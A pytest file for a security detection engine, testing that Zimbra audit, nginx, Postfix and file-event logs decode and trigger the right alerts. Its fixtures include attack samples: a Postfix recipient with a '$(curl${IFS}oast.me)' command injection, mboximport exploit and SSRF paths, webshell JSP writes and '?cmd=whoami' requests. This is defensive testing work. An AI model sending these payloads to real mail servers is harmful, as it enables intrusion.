"""Zimbra: audit.log (log_type zimbra_audit), the proxy's nginx access log
(nginx_access_zimbra), the Postfix lines of /var/log/zimbra.log (postfix) and
JSP writes into the webapps (linux_file_event) decode and fire the
rules/zimbra_*.yaml detections; routine mail traffic stays quiet."""
import asyncio
import glob
import itertools
import os

import pytest
import yaml

from worker.decoder_engine import DecoderEngine
from worker.sigma_engine import SigmaEngine

ROOT = os.path.join(os.path.dirname(__file__), "../..")
_LOOP = asyncio.new_event_loop()  # not asyncio.run(): later modules need a current loop
_hosts = itertools.count()

TS = "2026-11-30 09:14:05,112"
SOAP = "qtp1027591600-1140:https://mail.example.com/service/soap/AuthRequest"
ADMIN = "qtp1027591600-88:https://mail.example.com:7071/service/admin/soap/AuthRequest"


def auth_failed(user, oip="198.51.100.7", reason="invalid password", proto="soap"):
    return (f"{TS} WARN  [{SOAP}] [oip={oip};port=51240;ua=Mozilla/5.0 (Windows NT 10.0;; Win64;; x64);soapId=3d1c3;]"
            f" security - cmd=Auth; account={user}; protocol={proto};"
            f" error=authentication failed for [{user}], {reason};")


def auth_ok(user, oip="198.51.100.7", proto="soap"):
    return (f"{TS} INFO  [{SOAP}] [name={user};oip={oip};port=51234;ua=ZimbraWebClient - FF120;soapId=3d1c2;]"
            f" security - cmd=Auth; account={user}; protocol={proto};")


def admin_failed(user="admin@example.com", oip="203.0.113.9"):
    return (f"{TS} WARN  [{ADMIN}] [oip={oip};ua=Mozilla/5.0;] security - cmd=AdminAuth; account={user};"
            f" error=authentication failed for [{user}], invalid password;")


def command(cmd, args, actor="admin@example.com"):
    return (f"{TS} INFO  [qtp1027591600-95:https://mail.example.com:7071/service/admin/soap/{cmd}Request]"
            f" [name={actor};mid=2;oip=10.0.0.20;ua=zclient/10.0.6_GA_4626;soapId=1a;] security - cmd={cmd}; {args}")


def nginx(path, method="GET", status=200, ip="198.51.100.7"):
    return (f'{ip}:51234 - - [30/Nov/2026:09:14:02 +0700]  "{method} {path} HTTP/1.1" {status} 712'
            f' "https://mail.example.com/" "Mozilla/5.0 (X11; Linux x86_64)" "10.0.0.5:8443"')


def file_write(path, image):
    # As FileEvent.line formats it.
    return f'action=create TargetFilename="{path}" Image="{image}" Comm="x" PID=10 PPID=1 User=0'


def _load(pattern):
    return [open(p).read() for p in sorted(glob.glob(os.path.join(ROOT, pattern)))]


@pytest.fixture(scope="module")
def decoders():
    dec = DecoderEngine()
    dec.load_from_yaml_list(sorted(_load("decoders/*.yaml"), key=lambda c: yaml.safe_load(c).get("priority", 100)))
    return dec


@pytest.fixture
def rules():  # per test: thresholds and correlations keep state
    sig = SigmaEngine()
    sig.load_from_yaml_list(_load("rules/*.yaml"))
    assert not sig.load_errors, sig.load_errors
    return sig


def _alerts(decoders, rules, log_type, line, host=None):
    event, _ = decoders.decode_named(log_type, line)
    view = dict(event, raw_message=line, log_type=log_type, hostname=host or f"mail-{next(_hosts)}")
    return {m["title"].split(" [", 1)[0]: m["level"] for m in _LOOP.run_until_complete(rules.evaluate(view))}


# ─── decoding ─────────────────────────────────────────────────────

def test_failed_login_decodes(decoders):
    event, name = decoders.decode_named("zimbra_audit", auth_failed("bob@example.com", proto="imap"))
    assert name == "zimbra_audit_auth_failed"
    assert event["event.action"] == "login_failed" and event["event.outcome"] == "failure"
    assert event["user.name"] == "bob@example.com"
    assert event["source.ip"] == "198.51.100.7"
    assert event["zimbra.protocol"] == "imap"
    assert event["zimbra.reason"] == "invalid password"


def test_successful_login_decodes(decoders):
    event, name = decoders.decode_named("zimbra_audit", auth_ok("alice@example.com"))
    assert name == "zimbra_audit_auth_success"
    assert event["event.action"] == "login_success"
    assert (event["user.name"], event["source.ip"], event["zimbra.protocol"]) == ("alice@example.com", "198.51.100.7", "soap")


def test_client_address_falls_back_to_ip(decoders):
    # IMAP/POP3 straight to the mailbox server (no proxy): only ip= is there.
    line = (f"{TS} INFO  [ImapSSLServer-2231] [name=carol@example.com;ip=198.51.100.9;ua=Thunderbird/115;]"
            " security - cmd=Auth; account=carol@example.com; protocol=imap;")
    event, _ = decoders.decode_named("zimbra_audit", line)
    assert event["source.ip"] == "198.51.100.9"
    # oip wins over the proxy's own ip=
    line = line.replace("ip=198.51.100.9;", "ip=10.0.0.5;oip=203.0.113.50;")
    assert decoders.decode_named("zimbra_audit", line)[0]["source.ip"] == "203.0.113.50"


def test_admin_login_and_command_decode(decoders):
    event, name = decoders.decode_named("zimbra_audit", admin_failed())
    assert name == "zimbra_audit_admin_auth_failed"
    assert (event["event.action"], event["user.name"], event["source.ip"]) == (
        "admin_login_failed", "admin@example.com", "203.0.113.9")
    event, name = decoders.decode_named("zimbra_audit", command("ModifyAccount", "name=eve@example.com; zimbraIsAdminAccount=TRUE;"))
    assert name == "zimbra_audit_command"
    assert event["zimbra.command"] == "ModifyAccount"
    assert event["user.name"] == "admin@example.com" and event["user.target.name"] == "eve@example.com"
    assert "zimbraIsAdminAccount=TRUE" in event["zimbra.args"]


def test_nginx_line_drops_the_port(decoders):
    event, name = decoders.decode_named("nginx_access_zimbra", nginx("/service/soap/NoOpRequest", "POST"))
    assert name == "zimbra_nginx_access"
    assert event["source.ip"] == "198.51.100.7" and event["source.port"] == "51234"
    assert event["url.path"] == "/service/soap/NoOpRequest"
    assert event["http.response.status_code"] == "200"
    assert event["zimbra.upstream"] == "10.0.0.5:8443"


# ─── detections ───────────────────────────────────────────────────

def test_brute_force_fires_at_ten_failures(decoders, rules):
    seen = {}
    for _ in range(9):
        seen.update(_alerts(decoders, rules, "zimbra_audit", auth_failed("bob@example.com"), host="mail"))
    assert "Zimbra Login Brute Force" not in seen
    seen.update(_alerts(decoders, rules, "zimbra_audit", auth_failed("bob@example.com"), host="mail"))
    assert seen.get("Zimbra Login Brute Force") == "high"
    assert "Zimbra Login Failure" not in seen  # the spray base rule raises nothing itself
    assert "SSH Failed Login" not in seen      # linux rules do not see Zimbra lines


def test_success_after_brute_force(decoders, rules):
    for _ in range(5):
        _alerts(decoders, rules, "zimbra_audit", auth_failed("bob@example.com"), host="mail")
    seen = _alerts(decoders, rules, "zimbra_audit", auth_ok("bob@example.com"), host="mail")
    assert seen.get("Successful Login After Brute Force") == "critical"


def test_password_spray_needs_many_accounts(decoders, rules):
    seen = {}
    for i in range(9):
        seen.update(_alerts(decoders, rules, "zimbra_audit", auth_failed(f"user{i}@example.com", oip="203.0.113.77")))
    assert "Zimbra Password Spraying" not in seen
    seen.update(_alerts(decoders, rules, "zimbra_audit", auth_failed("user9@example.com", oip="203.0.113.77")))
    assert seen.get("Zimbra Password Spraying") == "high"


@pytest.mark.parametrize("log_type,line,title,level", [
    ("zimbra_audit", auth_failed("bob@example.com", reason="account lockout"), "Zimbra Account Locked Out", "medium"),
    ("zimbra_audit", command("ModifyAccount", "name=eve@example.com; zimbraIsAdminAccount=TRUE;"),
     "Zimbra Account Given Admin Rights", "high"),
    ("zimbra_audit", command("CreateAccount", "name=svc@example.com; zimbraIsDelegatedAdminAccount=TRUE;"),
     "Zimbra Account Given Admin Rights", "high"),
    ("zimbra_audit", command("GrantRight", "target=domain:example.com; grantee=usr:eve@example.com; right=+domainAdminRights;"),
     "Zimbra Account Given Admin Rights", "high"),
    ("zimbra_audit", command("ModifyAccount", "name=ceo@example.com; zimbraPrefMailForwardingAddress=drop@evil.example;"),
     "Zimbra Mail Forwarding Configured", "medium"),
    ("nginx_access_zimbra", nginx("/service/extension/backup/mboximport?account-name=admin&ow=2&no-switch=1&append=1", "POST", 401),
     "Zimbra mboximport Exploitation Attempt", "critical"),
    ("nginx_access_zimbra", nginx("/service/proxy?target=https://127.0.0.1:7071/service/admin/soap"),
     "Zimbra ProxyServlet SSRF To Internal Service", "high"),
    ("postfix", 'Nov 30 09:20:01 mail postfix/smtpd[4242]: NOQUEUE: reject: RCPT from unknown[203.0.113.66]: 550 5.1.1'
                ' <"aabbb$(curl${IFS}oast.me)"@mail.example.com>: Recipient address rejected;'
                ' from=<a@b.example> to=<"aabbb$(curl${IFS}oast.me)"@mail.example.com> proto=ESMTP helo=<x>',
     "Zimbra postjournal Command Injection Attempt", "critical"),
    ("linux_file_event", file_write("/opt/zimbra/jetty_base/webapps/zimbra/public/jsp/sh3ll.jsp", "/usr/bin/cpio"),
     "JSP File Written Into Zimbra Webapps", "critical"),
    ("linux_file_event", file_write("/opt/zimbra/jetty/webapps/zimbraAdmin/x.jsp", "/opt/zimbra/common/lib/jvm/java/bin/java"),
     "JSP File Written Into Zimbra Webapps", "critical"),
])
def test_attack_alerts(decoders, rules, log_type, line, title, level):
    assert _alerts(decoders, rules, log_type, line).get(title) == level


WEBSHELL = "Web Shell Or Command Execution In Web Request"


@pytest.mark.parametrize("path", [
    "/Microsoft-Server-ActiveSync?Cmd=Sync&User=bob&DeviceId=ApplF4K3&DeviceType=iPhone",
    "/Microsoft-Server-ActiveSync?User=bob&DeviceId=x&DeviceType=Android&Cmd=Ping",
    "/Microsoft-Server-ActiveSync?Cmd=FolderSync&User=bob",
])
def test_activesync_is_not_a_webshell(decoders, rules, path):
    # every phone syncing mail sends Cmd=; it is ActiveSync's verb, not a shell command
    assert WEBSHELL not in _alerts(decoders, rules, "nginx_access_zimbra", nginx(path, "POST"))


@pytest.mark.parametrize("path", [
    "/zimbra/public/jsp/x.jsp?cmd=id",
    "/Microsoft-Server-ActiveSync/../public/x.jsp?cmd=whoami",
    "/Microsoft-Server-ActiveSync?Cmd=whoami",
])
def test_command_parameter_still_alerts(decoders, rules, path):
    assert _alerts(decoders, rules, "nginx_access_zimbra", nginx(path)).get(WEBSHELL) == "critical"


ZIMBRA_TITLES = ("Zimbra", "JSP File Written Into Zimbra")


@pytest.mark.parametrize("log_type,line", [
    ("zimbra_audit", auth_ok("alice@example.com")),
    ("zimbra_audit", auth_failed("bob@example.com")),  # one typo is not an alert
    ("zimbra_audit", command("ModifyAccount", "name=bob@example.com; zimbraPrefMailForwardingAddress=;")),
    ("zimbra_audit", command("SetPassword", "name=bob@example.com;")),
    ("zimbra_audit", command("ModifyAccount", "name=bob@example.com; zimbraIsAdminAccount=FALSE;")),
    ("nginx_access_zimbra", nginx("/service/soap/NoOpRequest", "POST")),
    ("nginx_access_zimbra", nginx("/service/proxy?target=https://www.example.org/feed.rss")),
    ("nginx_access_zimbra", nginx("/zimbra/public/login.jsp")),
    ("postfix", "Nov 30 09:20:02 mail postfix/smtp[4243]: 4QX1: to=<bob@example.com>, relay=127.0.0.1[127.0.0.1]:10024,"
                " delay=0.5, status=sent (250 2.0.0 Ok)"),
    ("linux_file_event", file_write("/opt/zimbra/jetty_base/webapps/zimbra/public/jsp/Zimbra.jsp", "/usr/bin/rpm")),
    ("linux_file_event", file_write("/opt/zimbra/jetty_base/work/zimbra/jsp/org/apache/jsp/x_jsp.java", "/opt/zimbra/common/lib/jvm/java/bin/java")),
])
def test_routine_activity_stays_quiet(decoders, rules, log_type, line):
    seen = _alerts(decoders, rules, log_type, line)
    assert not [t for t in seen if t.startswith(ZIMBRA_TITLES)], seen
